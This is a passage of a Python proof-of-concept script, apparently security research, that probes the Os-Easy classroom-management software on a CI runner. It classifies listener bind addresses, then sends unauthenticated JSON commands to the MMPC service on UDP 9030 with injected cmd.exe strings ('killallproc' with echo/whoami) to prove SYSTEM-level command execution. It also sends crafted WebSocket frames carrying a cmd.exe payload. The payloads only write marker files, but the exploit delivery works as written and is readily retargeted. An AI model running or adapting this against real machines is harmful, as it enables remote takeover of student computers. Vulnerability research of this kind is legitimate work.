#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Os-Easy listener / bind-address / injection probe.

Runs on a GitHub Actions windows runner *after* Student.exe has been started.

Goals
-----
1. Enumerate every TCP/UDP listener owned by the running Os-Easy processes.
2. For each listening TCP port decide whether the socket is bound to
   INADDR_ANY (0.0.0.0 = wildcard) or loopback-only, *from inside one runner*,
   by connecting to the machine's own LAN address:
        wildcard bind  -> LAN connect succeeds
        loopback bind  -> LAN connect fails, 127.0.0.1 connect succeeds
3. Optionally do a WebSocket upgrade against each reachable port and push
   candidate dispatcher frames, to see whether an externally reachable port
   actually feeds the teacher-message dispatcher (cmd 0x0d -> systemoper).

Everything is written to <out>/ as both JSON and readable text.
"""

import base64
import ctypes
import json
import os
import socket
import struct
import subprocess
import sys
import time
import traceback

from ctypes import wintypes

OUT = sys.argv[1] if len(sys.argv) > 1 else "."
INJECT = "--inject" in sys.argv

INTEREST = [5039, 5099, 9030, 9002, 9004, 8045, 9003, 9005]

MARKER_NAMES = ["oe_inject_marker.txt", "oe_killproc.txt", "oe_whoami.txt",
                "oe_cmd1only.txt"]

OE_PROC_HINTS = (
    "student.exe", "studentlogic.dll", "teacher.exe", "multiclient.exe",
    "screenrender.exe", "multirender.exe", "mmpc.exe", "lisshelper.exe",
    "scrcapture.exe", "sharedesktop.exe", "audiorepeater.exe",
    "mediasender.exe", "filetransferapp.exe", "client_console.exe",
    "blackslient.exe", "screensender.exe", "screencapture.exe",
)


# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #
def log(msg):
    print(msg, flush=True)


def write(name, data):
    path = os.path.join(OUT, name)
    mode = "w"
    enc = "utf-8"
    if isinstance(data, (bytes, bytearray)):
        mode, enc = "wb", None
    with open(path, mode, encoding=enc, errors="replace") as fh:
        fh.write(data)
    log("wrote %s (%d)" % (path, len(data)))


def lan_ips():
    """Best-effort list of this machine's non-loopback IPv4 addresses."""
    ips = []
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(("8.8.8.8", 53))          # no packet is actually sent
            ip = s.getsockname()[0]
            if ip and not ip.startswith("127."):
                ips.append(ip)
        finally:
            s.close()
    except OSError as exc:
        log("lan_ips: primary probe failed: %s" % exc)
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            ip = info[4][0]
            if ip not in ips and not ip.startswith("127."):
                ips.append(ip)
    except OSError as exc:
        log("lan_ips: hostname probe failed: %s" % exc)
    return ips


class _PROCESSENTRY32W(ctypes.Structure):
    _fields_ = [
        ("dwSize", wintypes.DWORD),
        ("cntUsage", wintypes.DWORD),
        ("th32ProcessID", wintypes.DWORD),
        ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID", wintypes.DWORD),
        ("cntThreads", wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase", ctypes.c_long),
        ("dwFlags", wintypes.DWORD),
        ("szExeFile", ctypes.c_wchar * 260),
    ]


def process_map():
    """pid -> image name, via a Toolhelp snapshot (spawns no helper process)."""
    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    kernel32.CreateToolhelp32Snapshot.restype = wintypes.HANDLE
    kernel32.CreateToolhelp32Snapshot.argtypes = [wintypes.DWORD, wintypes.DWORD]
    kernel32.Process32FirstW.restype = wintypes.BOOL
    kernel32.Process32FirstW.argtypes = [wintypes.HANDLE,
                                         ctypes.POINTER(_PROCESSENTRY32W)]
    kernel32.Process32NextW.restype = wintypes.BOOL
    kernel32.Process32NextW.argtypes = [wintypes.HANDLE,
                                        ctypes.POINTER(_PROCESSENTRY32W)]
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]

    snap = kernel32.CreateToolhelp32Snapshot(0x00000002, 0)
    if not snap or snap == wintypes.HANDLE(-1).value:
        log("CreateToolhelp32Snapshot failed: %d" % ctypes.get_last_error())
        return {}
    out = {}
    try:
        entry = _PROCESSENTRY32W()
        entry.dwSize = ctypes.sizeof(_PROCESSENTRY32W)
        ok = kernel32.Process32FirstW(snap, ctypes.byref(entry))
        while ok:
            out[int(entry.th32ProcessID)] = entry.szExeFile
            ok = kernel32.Process32NextW(snap, ctypes.byref(entry))
    finally:
        kernel32.CloseHandle(snap)
    return out


def netstat_rows():
    """Parse `netstat -ano` into structured rows."""
    try:
        res = subprocess.run(
            ["netstat", "-ano"],
            capture_output=True, text=True, errors="replace",
        )
    except OSError as exc:
        log("netstat failed: %s" % exc)
        return []
    rows = []
    for line in res.stdout.splitlines():
        f = line.split()
        if len(f) < 4:
            continue
        proto = f[0].upper()
        if proto not in ("TCP", "UDP"):
            continue
        pid = f[-1]
        if not pid.isdigit():
            continue
        local = f[1]
        addr, sep, port = local.rpartition(":")
        if not sep:
            continue
        rows.append({
            "proto": proto,
            "local": local,
            "addr": addr,
            "port": int(port) if port.isdigit() else -1,
            "pid": int(pid),
            "state": f[3] if proto == "TCP" and len(f) >= 5 else "",
            "raw": line.strip(),
        })
    return rows


def tcp_connect(host, port, timeout=3.0):
    t0 = time.time()
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        sock.close()
        return True, round(time.time() - t0, 3), ""
    except OSError as exc:
        return False, round(time.time() - t0, 3), str(exc)


# --------------------------------------------------------------------------- #
# websocket probe
# --------------------------------------------------------------------------- #
def ws_handshake(host, port, path="/", timeout=5.0):
    """Return (socket_or_None, response_text, error)."""
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
    except OSError as exc:
        return None, "", "connect: %s" % exc
    try:
        key = base64.b64encode(os.urandom(16)).decode()
        req = (
            "GET %s HTTP/1.1\r\n"
            "Host: %s:%d\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            "Sec-WebSocket-Key: %s\r\n"
            "Sec-WebSocket-Version: 13\r\n"
            "\r\n" % (path, host, port, key)
        )
        sock.sendall(req.encode())
        sock.settimeout(timeout)
        buf = b""
        while b"\r\n\r\n" not in buf and len(buf) < 65536:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
        return sock, buf.decode("latin-1", "replace"), ""
    except OSError as exc:
        try:
            sock.close()
        except OSError:
            pass
        return None, "", "handshake: %s" % exc


def ws_send_binary(sock, payload):
    """Send one masked binary frame (client -> server)."""
    header = bytearray([0x82])
    n = len(payload)
    mask = os.urandom(4)
    if n < 126:
        header.append(0x80 | n)
    elif n < 65536:
        header.append(0x80 | 126)
        header += struct.pack(">H", n)
    else:
        header.append(0x80 | 127)
        header += struct.pack(">Q", n)
    header += mask
    masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    sock.sendall(bytes(header) + masked)


def ws_send_text(sock, payload):
    """Send one masked text frame (client -> server)."""
    if isinstance(payload, str):
        payload = payload.encode("utf-8")
    header = bytearray([0x81])
    n = len(payload)
    mask = os.urandom(4)
    if n < 126:
        header.append(0x80 | n)
    elif n < 65536:
        header.append(0x80 | 126)
        header += struct.pack(">H", n)
    else:
        header.append(0x80 | 127)
        header += struct.pack(">Q", n)
    header += mask
    masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    sock.sendall(bytes(header) + masked)


def ws_recv_some(sock, timeout=1.5):
    """Collect whatever the server pushes (or nothing) within timeout."""
    out = b""
    try:
        sock.settimeout(timeout)
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
            if len(out) > 65536:
                break
    except OSError:
        pass
    return out


def snapshot_procs():
    return process_map()


IGNORE_PROCS = ("tasklist.exe", "netstat.exe", "wmic.exe", "conhost.exe",
                "python.exe", "pwsh.exe", "powershell.exe", "cmd.exe",
                "findstr.exe", "whoami.exe", "systeminfo.exe")


def new_procs(before, after):
    """Processes that appeared since `before` (pid -> name), minus our tooling."""
    out = {}
    for pid, name in after.items():
        if pid in before:
            continue
        if name.lower() in IGNORE_PROCS:
            continue
        out[pid] = name
    return out


def build_body(cmd, f1, f2, json_text, a_seg=b"", with_len=False):
    """[cmd][f1][f2][lenA][A][JSON]  optionally preceded by its u32 length."""
    head = struct.pack("<IIII", cmd, f1, f2, len(a_seg))
    payload = head + a_seg + json_text.encode("utf-8")
    if with_len:
        return struct.pack("<I", len(payload)) + payload
    return payload


def build_dispatcher_frame(cmd, f1, f2, json_text, a_seg=b""):
    """[u32 len][u32 cmd][u32 f1][u32 f2][u32 lenA][A][JSON]"""
    head = struct.pack("<IIII", cmd, f1, f2, len(a_seg))
    payload = head + a_seg + json_text.encode("utf-8")
    return struct.pack("<I", len(payload)) + payload


def find_markers():
    roots = []
    for env in ("TEMP", "TMP", "USERPROFILE", "PUBLIC"):
        val = os.environ.get(env)
        if val:
            roots.append(val)
    roots.append(os.path.join("C:" + os.sep, "Windows", "Temp"))
    roots.append(os.path.join("C:" + os.sep, "Windows"))
    roots.append("C:" + os.sep)
    roots.append(os.path.join("C:" + os.sep, "Windows", "System32"))
    found = []
    for root in roots:
        for name in MARKER_NAMES:
            for cand in (os.path.join(root, name),
                         os.path.join(root, "AppData", "Local", "Temp", name)):
                if os.path.isfile(cand):
                    try:
                        with open(cand, "r", encoding="utf-8", errors="replace") as fh:
                            body = fh.read(4096)
                    except OSError as exc:
                        body = "<read error: %s>" % exc
                    found.append({"path": cand, "content": body})
    return found


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #
# --------------------------------------------------------------------------- #
# full listener sweep: find "designed for loopback, actually bound to 0.0.0.0"
# --------------------------------------------------------------------------- #
# Ports that the Os-Easy design intends to be LOCAL ONLY (127.0.0.1 / ::1).
# Evidence: reports/mmpc/01_FULL_REVERSE.md, reports/others/03_LISSHELPER_REVERSE.md
KNOWN_LOCAL_ONLY = {
    9030: "MMPC.exe JSON IPC bus (design: 127.0.0.1, SYSTEM service, 19 commands)",
    8045: "LissHelper.exe UDP command channel (design: localhost)",
    9002: "media transport",
    9003: "media transport",
    9004: "media transport",
    9005: "media transport",
}
# Windows system listeners we do not want to probe (noise + slow)
SKIP_SWEEP_PORTS = {135, 139, 445, 3389, 5985, 5986, 47001, 80, 22, 53, 443}


def udp_listener_rows(annotated):
    """Group UDP endpoints (netstat has no LISTEN state for UDP)."""
    pid2name = {}
    for r in annotated or []:
        try:
            pid2name[r["pid"]] = r.get("proc") or "?"
        except (TypeError, KeyError):
            continue
    groups = {}
    for r in netstat_rows():
        if r["proto"] != "UDP":
            continue
        key = r["port"]
        g = groups.setdefault(key, {"port": key, "addrs": set(), "pids": set()})
        g["addrs"].add(r["addr"])
        g["pids"].add(r["pid"])
    out = []
    for port, g in groups.items():
        owners = ["%s(pid=%d)" % (pid2name.get(p, "?"), p) for p in sorted(g["pids"])]
        addrs = sorted(g["addrs"])
        wildcard = any(a in ("0.0.0.0", "::", "[::]", "*") for a in addrs)
        loop = any(a in ("127.0.0.1", "[::1]") for a in addrs)
        if wildcard:
            bind = "UDP-WILDCARD"
        elif loop:
            bind = "UDP-LOOPBACK-ONLY"
        else:
            bind = "UDP-IFACE-BOUND"
        rec = {"port": port, "proto": "UDP", "addrs": addrs,
               "owners": owners, "bind": bind}
        hint = KNOWN_LOCAL_ONLY.get(port)
        if hint and wildcard:
            rec["SECURITY"] = "EXPOSED-LOCAL-ONLY: %s (bound wildcard)" % hint
        elif hint:
            rec["note"] = hint
        out.append(rec)
    out.sort(key=lambda r: r["port"])
    return out


_JSON_UDP_PORTS = {9030: "MMPC.exe"}


def udp_send_json(host, port, obj, timeout=2.0):
    """Fire one JSON datagram, wait briefly for any reply."""
    payload = json.dumps(obj, separators=(",", ":")).encode()
    res = {"target": "%s:%d" % (host, port), "sent": payload.decode()}
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
    except OSError as exc:
        res["error"] = str(exc)
        return res
    try:
        s.sendto(payload, (host, port))
    except OSError as exc:
        res["error"] = str(exc)
        try:
            s.close()
        except OSError:
            pass
        return res
    buf = b""
    try:
        while len(buf) < 4096:
            data, src = s.recvfrom(4096)
            buf += data
            res["reply_from"] = "%s:%d" % (src[0], src[1])
    except socket.timeout:
        res["reply"] = None
        res["reply_state"] = "timeout/no-reply"
    except OSError as exc:
        res["reply_state"] = str(exc)
    else:
        res["reply"] = buf.decode("latin-1", "replace")[:2000]
        res["reply_state"] = "got-reply"
    try:
        s.close()
    except OSError:
        pass
    return res


# --------------------------------------------------------------------------- #
# .bat artifact forensics: where does killallproc write kill1/kill3.bat?
# --------------------------------------------------------------------------- #
BAT_NAMES = ["kill3.bat", "kill1.bat"]
SYSTEM_DIRS = [
    os.path.join("C:" + os.sep, "Windows", "System32"),
    os.path.join("C:" + os.sep, "Windows"),
    os.path.join("C:" + os.sep, "Windows", "Temp"),
    os.path.join("C:" + os.sep, "ProgramData"),
    "C:" + os.sep,
]


def process_image_paths():
    """pid -> full image path for every process we can query."""
    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    psapi = ctypes.WinDLL("psapi", use_last_error=True)
    kernel32.OpenProcess.restype = wintypes.HANDLE
    kernel32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
    kernel32.QueryFullProcessImageNameW.restype = wintypes.BOOL
    kernel32.QueryFullProcessImageNameW.argtypes = [
        wintypes.HANDLE, wintypes.DWORD, wintypes.LPWSTR,
        ctypes.POINTER(wintypes.DWORD)]
    psapi.EnumProcesses.restype = wintypes.BOOL
    psapi.EnumProcesses.argtypes = [ctypes.POINTER(wintypes.DWORD),
                                    wintypes.DWORD,
                                    ctypes.POINTER(wintypes.DWORD)]
    buf = (wintypes.DWORD * 4096)()
    need = wintypes.DWORD(0)
    if not psapi.EnumProcesses(buf, ctypes.sizeof(buf), ctypes.byref(need)):
        return {}
    count = need.value // ctypes.sizeof(wintypes.DWORD)
    out = {}
    for i in range(count):
        pid = int(buf[i])
        if pid == 0:
            continue
        h = kernel32.OpenProcess(0x1000, False, pid)   # QUERY_LIMITED_INFORMATION
        if not h:
            continue
        try:
            path_buf = ctypes.create_unicode_buffer(1024)
            size = wintypes.DWORD(1024)
            if kernel32.QueryFullProcessImageNameW(h, 0, path_buf,
                                                   ctypes.byref(size)):
                out[pid] = path_buf.value
        finally:
            kernel32.CloseHandle(h)
    return out


def candidate_dirs(images=None):
    dirs = list(SYSTEM_DIRS)
    for path in (images or {}).values():
        try:
            d = os.path.dirname(path)
            if d:
                dirs.append(d)
        except Exception:
            pass
    seen, out = set(), []
    for d in dirs:
        key = d.rstrip("\\").lower()
        if key and key not in seen:
            seen.add(key)
            out.append(d)
    return out


def scan_bats(dirs):
    """Snapshot kill1.bat / kill3.bat in every candidate directory."""
    found = {}
    for d in dirs:
        for name in BAT_NAMES:
            cand = os.path.join(d, name)
            try:
                st = os.stat(cand)
            except OSError:
                continue
            preview = ""
            try:
                with open(cand, "r", encoding="utf-8", errors="replace") as fh:
                    preview = fh.read(400)
            except OSError as exc:
                preview = "<read error: %s>" % exc
            found[cand] = {
                "size": st.st_size,
                "mtime": time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(st.st_mtime)),
                "preview": preview,
            }
    return found



def probe_mmpc_udp(host, port=9030):
    """MMPC binds UDP 9030 on the wildcard address and dispatches JSON
    datagrams by their "type" field without any sender authentication.
    Prove that by driving a command that spawns an observable process."""
    out = {"host": host, "port": port, "transport": "UDP", "attempts": []}

    def one(label, obj, watch=True):
        before = snapshot_procs() if watch else None
        res = udp_send_json(host, port, obj)
        after = snapshot_procs() if watch else None
        if watch:
            res["new_procs"] = new_procs(before, after)
        res["label"] = label
        out["attempts"].append(res)
        log("mmpc-udp[%s] %s sent=%r reply=%r%s" % (
            label, res["target"], res["sent"], res.get("reply_state"),
            (" new=%s" % res["new_procs"]) if res.get("new_procs") else ""))
        return res

    one("unknown_type", {"type": "__rea_probe_nonexistent__"})
    one("start-teacher", {"type": "start-teacher"})
    one("start-teacher-vender",
        {"type": "start-teacher", "vender_id": "oseasy.mmc.udp"})
    # ---- killallproc: MMPC writes the JSON value into kill3.bat and runs it ----
    # If the static trace is right this is SYSTEM-level arbitrary command
    # execution: the marker files are created by cmd.exe launched as SYSTEM.
    probe_cmd3 = (
        'echo KILLPROC_OK> C:\\Windows\\Temp\\oe_killproc.txt'
        ' & whoami> C:\\Windows\\Temp\\oe_whoami.txt'
        ' & echo %USERNAME%/%USERDOMAIN%>> C:\\Windows\\Temp\\oe_whoami.txt'
    )
    images = process_image_paths()
    dirs = candidate_dirs(images)
    out["candidate_dirs"] = dirs
    out["mmpc_image"] = images.get(
        next((pid for pid, nm in process_map().items()
              if nm.lower() == "mmpc.exe"), -1), "")
    try:
        _wv = sys.getwindowsversion()
        out["windows_version"] = {
            "major": _wv.major, "minor": _wv.minor, "build": _wv.build,
            "platform": _wv.platform, "service_pack": _wv.service_pack,
        }
    except Exception as exc:                      # noqa: BLE001
        out["windows_version"] = {"error": str(exc)}
    out["bats_before"] = scan_bats(dirs)

    probes = [
        ("killallproc cmd3", {"type": "killallproc", "cmd3": probe_cmd3}),
        ("killallproc cmd1only",
         {"type": "killallproc",
          "cmd1": "echo ONLY_CMD1> C:\\Windows\\Temp\\oe_cmd1only.txt"}),
        ("killallproc cmd1+cmd3",
         {"type": "killallproc", "cmd3": probe_cmd3, "cmd1": probe_cmd3}),
    ]
    for label, obj in probes:
        before = snapshot_procs()
        res = udp_send_json(host, port, obj)
        time.sleep(2.0)
        res["new_procs"] = new_procs(before, snapshot_procs())
        res["markers_after"] = find_markers()
        res["bats_after"] = scan_bats(dirs)
        res["label"] = label
        out["attempts"].append(res)
        log("mmpc-udp[%s] reply=%r new=%s markers=%s" % (
            label, res.get("reply_state"), res.get("new_procs"),
            [m["path"] for m in res["markers_after"]]))
    return out


def sweep_all_listeners(annotated, lan):
    """Classify EVERY TCP listener as wildcard / loopback-only / lan-only.

    The trick: from the same host, connect to the machine's own LAN address.
    A 127.0.0.1-only bind refuses that; a 0.0.0.0 bind accepts it.
    """
    tcp = [r for r in annotated if r["proto"] == "TCP" and r["state"] == "LISTENING"]
    by_port = {}
    for row in tcp:
        by_port.setdefault(row["port"], []).append(row)

    sweep = []
    for port in sorted(by_port):
        entries = by_port[port]
        owners = sorted({"%s(%d)" % (e["proc"], e["pid"]) for e in entries})
        addrs = sorted({e["addr"] for e in entries})
        rec = {"port": port, "owners": owners, "local_addrs": addrs}
        if port in SKIP_SWEEP_PORTS:
            rec["bind"] = "SKIPPED (system port)"
            sweep.append(rec)
            continue
        loop_ok, loop_dt, loop_err = tcp_connect("127.0.0.1", port, timeout=1.5)
        lan_tries = []
        for ip in lan:
            ok, dt, err = tcp_connect(ip, port, timeout=1.5)
            lan_tries.append({"ip": ip, "ok": ok, "secs": dt, "err": err})
        lan_ok = any(x["ok"] for x in lan_tries)
        rec["loopback"] = {"ok": loop_ok, "secs": loop_dt, "err": loop_err}
        rec["lan"] = lan_tries
        if loop_ok and lan_ok:
            rec["bind"] = "WILDCARD - reachable from LAN"
        elif loop_ok:
            rec["bind"] = "LOOPBACK-ONLY"
        elif lan_ok:
            rec["bind"] = "LAN-ONLY"
        else:
            rec["bind"] = "NO-ACCEPT"
        # the finding we are hunting for
        if port in KNOWN_LOCAL_ONLY and rec["bind"].startswith("WILDCARD"):
            rec["SECURITY"] = "EXPOSED-LOCAL-ONLY: " + KNOWN_LOCAL_ONLY[port]
        elif port in KNOWN_LOCAL_ONLY:
            rec["SECURITY"] = "ok (not remotely reachable)"
        sweep.append(rec)
    return sweep


def readline_sock(sock, timeout=3.0, maxlen=4096):
    sock.settimeout(timeout)
    buf = b""
    try:
        while len(buf) < maxlen:
            chunk = sock.recv(512)
            if not chunk:
                break
            buf += chunk
            if b"\n" in buf:
                break
    except OSError as exc:
        return buf.decode("latin-1", "replace"), str(exc)
    return buf.decode("latin-1", "replace"), ""


def probe_mmpc_9030(host, port=9030):
    """Talk to the MMPC JSON line protocol. Proves whether an unauthenticated
    remote peer can drive a SYSTEM service."""
    out = {"host": host, "port": port, "attempts": []}
    try:
        sock = socket.create_connection((host, port), timeout=3.0)
    except OSError as exc:
        out["connect_error"] = str(exc)
        return out
    out["connected"] = True

    def one(label, obj):
        line = json.dumps(obj, separators=(",", ":")) + "\n"
        before = snapshot_procs()
        try:
            sock.sendall(line.encode())
        except OSError as exc:
            out["attempts"].append({"label": label, "sent": line,
                                    "send_error": str(exc)})
            return None
        resp, err = readline_sock(sock, 3.0)
        after = snapshot_procs()
        rec = {"label": label, "sent": line, "resp": resp[:2000], "err": err,
               "new_procs": new_procs(before, after)}
        out["attempts"].append(rec)
        log("mmpc[%s] sent=%r resp=%r%s" % (
            label, line.strip(), resp[:200],
            (" new=%s" % rec["new_procs"]) if rec["new_procs"] else ""))
        return rec

    # 1) does it answer at all?  unknown type => error string, zero side effect
    one("unknown_type", {"type": "__rea_probe_nonexistent__"})
    # 2) a real command from MMPC's own 19-command table.
    #    start-teacher spawns Teacher.exe -> observable new process.
    one("start-teacher", {"type": "start-teacher"})
    # 3) harmless read-only-ish command, changes only system clock display
    one("npd-auto", {"type": "npd-auto"})
    try:
        sock.close()
    except OSError:
        pass
    return out


def main():
    os.makedirs(OUT, exist_ok=True)
    report = {"generated": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    report["lan_ips"] = lan_ips()
    log("LAN IPs: %s" % report["lan_ips"])

    procs = process_map()
    rows = netstat_rows()
    log("netstat rows: %d, processes seen: %d" % (len(rows), len(procs)))

    # annotate + filter to Os-Easy related listeners
    annotated = []
    for row in rows:
        name = procs.get(row["pid"], "?")
        row = dict(row)
        row["proc"] = name
        row["oe"] = name.lower() in OE_PROC_HINTS
        annotated.append(row)

    listeners = [r for r in annotated if r["state"] == "LISTENING"]
    oe_listeners = [r for r in listeners if r["oe"]]
    report["oe_processes"] = sorted(
        {p: n for p, n in procs.items() if n.lower() in OE_PROC_HINTS}.items()
    )
    report["all_listener_count"] = len(listeners)
    report["oe_listeners"] = sorted(oe_listeners, key=lambda r: (r["proto"], r["port"]))
    report["all_oe_rows"] = sorted(
        [r for r in annotated if r["oe"]], key=lambda r: (r["proto"], r["port"])
    )

    # focused view of ports we care about, whoever owns them
    focused = []
    for row in annotated:
        if row["proc"] == "System" or row["proc"] == "Idle":
            continue
        if row["port"] in INTEREST:
            focused.append(row)
    report["interest_ports"] = sorted(focused, key=lambda r: (r["port"], r["local"]))

    # ---- bind-address classification ------------------------------------- #
    tcp_ports = sorted({r["port"] for r in oe_listeners if r["proto"] == "TCP"})
    report["tcp_ports_owned_by_oe"] = tcp_ports
    log("TCP ports owned by Os-Easy: %s" % tcp_ports)

    classifications = []
    for port in tcp_ports:
        loop_ok, loop_dt, loop_err = tcp_connect("127.0.0.1", port)
        entry = {
            "port": port,
            "loopback": {"ok": loop_ok, "secs": loop_dt, "err": loop_err},
            "lan": [],
        }
        for ip in report["lan_ips"]:
            ok, dt, err = tcp_connect(ip, port)
            entry["lan"].append({"ip": ip, "ok": ok, "secs": dt, "err": err})
        lan_any_ok = any(x["ok"] for x in entry["lan"])
        if loop_ok and lan_any_ok:
            entry["bind"] = "WILDCARD (0.0.0.0) - reachable from other hosts"
        elif loop_ok:
            entry["bind"] = "LOOPBACK-ONLY (127.0.0.1) - not reachable remotely"
        elif lan_any_ok:
            entry["bind"] = "LAN-ONLY (unusual)"
        else:
            entry["bind"] = "NOT-ACCEPTING (listening but no accept / firewall)"
        classifications.append(entry)
        log("port %-5d %s" % (port, entry["bind"]))
    report["bind_classification"] = classifications

    # ---- full local listener sweep (find loopback services exposed on LAN) -- #
    lan = report["lan_ips"]
    try:
        sweep = sweep_all_listeners(annotated, lan)
        report["listener_sweep"] = sweep
        suspicious = [r for r in sweep if r.get("SECURITY", "").startswith("EXPOSED")]
        report["exposed_local_only"] = suspicious
        log("--- listener sweep: %d TCP listeners, %d exposed ---"
            % (len(sweep), len(suspicious)))
        for r in sweep:
            log("  %-5d %-45s %s %s" % (
                r["port"], r.get("bind", "?"), ",".join(r["owners"]),
                r.get("SECURITY", "")))
    except Exception:
        report["listener_sweep_error"] = traceback.format_exc()
        log("listener sweep failed:\n" + report["listener_sweep_error"])

    # ---- UDP listener surface + wildcard-vs-loopback classification ------- #
    try:
        udps = udp_listener_rows(annotated)
        report["udp_listeners"] = udps
        suspicious_udp = [r for r in udps
                          if r.get("SECURITY", "").startswith("EXPOSED")]
        report["exposed_local_only_udp"] = suspicious_udp
        report["udp_oe_listeners"] = [
            r for r in udps
            if any(h in o.lower() for o in r["owners"] for h in OE_PROC_HINTS)
        ]
        log("--- UDP endpoints: %d total, %d wildcard, %d exposed(local-only) ---"
            % (len(udps),
               len([r for r in udps if r["bind"] == "UDP-WILDCARD"]),
               len(suspicious_udp)))
        for r in udps:
            if r.get("SECURITY") or r["bind"] != "UDP-WILDCARD" or \
                    r["port"] < 10000:
                log("  %-5d %-20s %-30s %s" % (
                    r["port"], r["bind"], ",".join(r["addrs"]),
                    r.get("SECURITY", "")))
    except Exception:
        report["udp_listener_error"] = traceback.format_exc()
        log("udp listener pass failed:\n" + report["udp_listener_error"])

    # ---- MMPC UDP 9030: unauthenticated JSON command bus? ----------------- #
    try:
        rec = next((r for r in report.get("udp_listeners", [])
                    if r["port"] == 9030), None)
        if rec is None:
            report["mmpc_probe"] = {"skipped": "UDP 9030 not bound"}
        else:
            host = "127.0.0.1"
            for ip in report["lan_ips"]:
                host = ip
                break
            report["mmpc_probe"] = {
                "bind": rec["bind"], "addrs": rec["addrs"],
                "owners": rec["owners"],
                "via_loopback": probe_mmpc_udp("127.0.0.1"),
                "via_lan": probe_mmpc_udp(host),
            }
    except Exception:
        report["mmpc_probe_error"] = traceback.format_exc()
        log("mmpc probe failed:\n" + report["mmpc_probe_error"])

    # ---- websocket + injection ------------------------------------------- #
    ws_results = []
    inject_results = []
    if INJECT:
        lan = report["lan_ips"][0] if report["lan_ips"] else "127.0.0.1"
        targets = [e["port"] for e in classifications if e["loopback"]["ok"]]
        log("WS probe targets: %s" % targets)
        para = 'echo PWNED> %TEMP%\\oe_inject_marker.txt'
        payload_json = json.dumps(
            {"Path": r"C:\Windows\System32\cmd.exe",
             "Para": para, "Tag": 0}, separators=(",", ":"))
        for port in targets:
            for host_label, host in (("127.0.0.1", "127.0.0.1"), ("lan", lan)):
                sock, resp, err = ws_handshake(host, port)
                first = resp.split("\r\n")[0] if resp else ""
                ws_results.append({
                    "port": port, "via": host_label, "host": host,
                    "status_line": first, "response_head": resp[:2000], "err": err,
                })
                log("ws %s:%d -> %r %s" % (host, port, first, err))
                if sock is None:
                    continue
                hello = ws_recv_some(sock, 1.5)
                ws_results[-1]["server_push_hex"] = hello[:512].hex()
                ws_results[-1]["server_push_text"] = hello[:512].decode("latin-1", "replace")
                log("    server push (%d bytes): %r" % (len(hello), hello[:120]))
                if "101" not in first:
                    sock.close()
                    continue

                # ---- frame variants ------------------------------------- #
                # name, cmd, f1, f2, mode
                #   mode: 'bin_nolen' | 'bin_len' | 'text_json' | 'text_nolen_hex'
                plan = [
                    ("bin_nolen cmd0d f0",      0x0D, 0, 0, "bin_nolen"),
                    ("bin_nolen cmd0d f1",      0x0D, 1, 0, "bin_nolen"),
                    ("bin_nolen cmd0d f0f1",    0x0D, 0, 1, "bin_nolen"),
                    ("bin_len   cmd0d f0",      0x0D, 0, 0, "bin_len"),
                    ("text_json cmd0d f0",      0x0D, 0, 0, "text_json"),
                    ("text_json raw",           0x0D, 0, 0, "text_raw"),
                    ("bin_nolen json_in_A",     0x0D, 0, 0, "bin_A"),
                    ("bin_nolen bare_json",     0x0D, 0, 0, "bin_bare"),
                ]
                for label, cmd, f1, f2, mode in plan:
                    before = snapshot_procs()
                    try:
                        if mode == "bin_nolen":
                            frame = build_body(cmd, f1, f2, payload_json, b"", False)
                            ws_send_binary(sock, frame)
                        elif mode == "bin_len":
                            frame = build_body(cmd, f1, f2, payload_json, b"", True)
                            ws_send_binary(sock, frame)
                        elif mode == "bin_A":
                            frame = build_body(cmd, f1, f2, "", payload_json.encode(), False)
                            ws_send_binary(sock, frame)
                        elif mode == "bin_bare":
                            frame = payload_json.encode()
                            ws_send_binary(sock, frame)
                        elif mode == "text_json":
                            frame = payload_json.encode()
                            ws_send_text(sock, frame)
                        else:  # text_raw
                            frame = payload_json.encode()
                            ws_send_text(sock, frame)
                        time.sleep(1.6)
                        marks = find_markers()
                        spawned = new_procs(before, snapshot_procs())
                        rec = {
                            "port": port, "via": host_label, "variant": label,
                            "frame_len": len(frame),
                            "frame_hex_head": frame[:64].hex(),
                            "marker_found": bool(marks), "markers": marks,
                            "new_procs": spawned,
                        }
                        inject_results.append(rec)
                        log("inject %s:%d %-22s marker=%-5s newprocs=%s"
                            % (host, port, label, bool(marks), spawned))
                        if marks or spawned:
                            break
                    except OSError as exc:
                        inject_results.append({
                            "port": port, "via": host_label, "variant": label,
                            "err": str(exc),
                        })
                        log("inject %s:%d %s failed: %s" % (host, port, label, exc))
                try:
                    sock.close()
                except OSError:
                    pass
    else:
        log("injection skipped (pass --inject to enable)")

    report["websocket_probe"] = ws_results
    report["injection"] = inject_results
    report["markers"] = find_markers()

    # ---- render text ------------------------------------------------------ #
    lines = []
    a = lines.append
    a("=" * 78)
    a("Os-Easy listener / bind-address report")
    a("=" * 78)
    a("LAN IPs: %s" % ", ".join(report["lan_ips"]) or "(none)")
    a("")
    a("Os-Easy processes seen (%d):" % len(report["oe_processes"]))
    for pid, name in report["oe_processes"]:
        a("    pid=%-6d %s" % (pid, name))
    a("")
    a("--- Os-Easy owned LISTENING sockets (%d) ---" % len(oe_listeners))
    for r in report["oe_listeners"]:
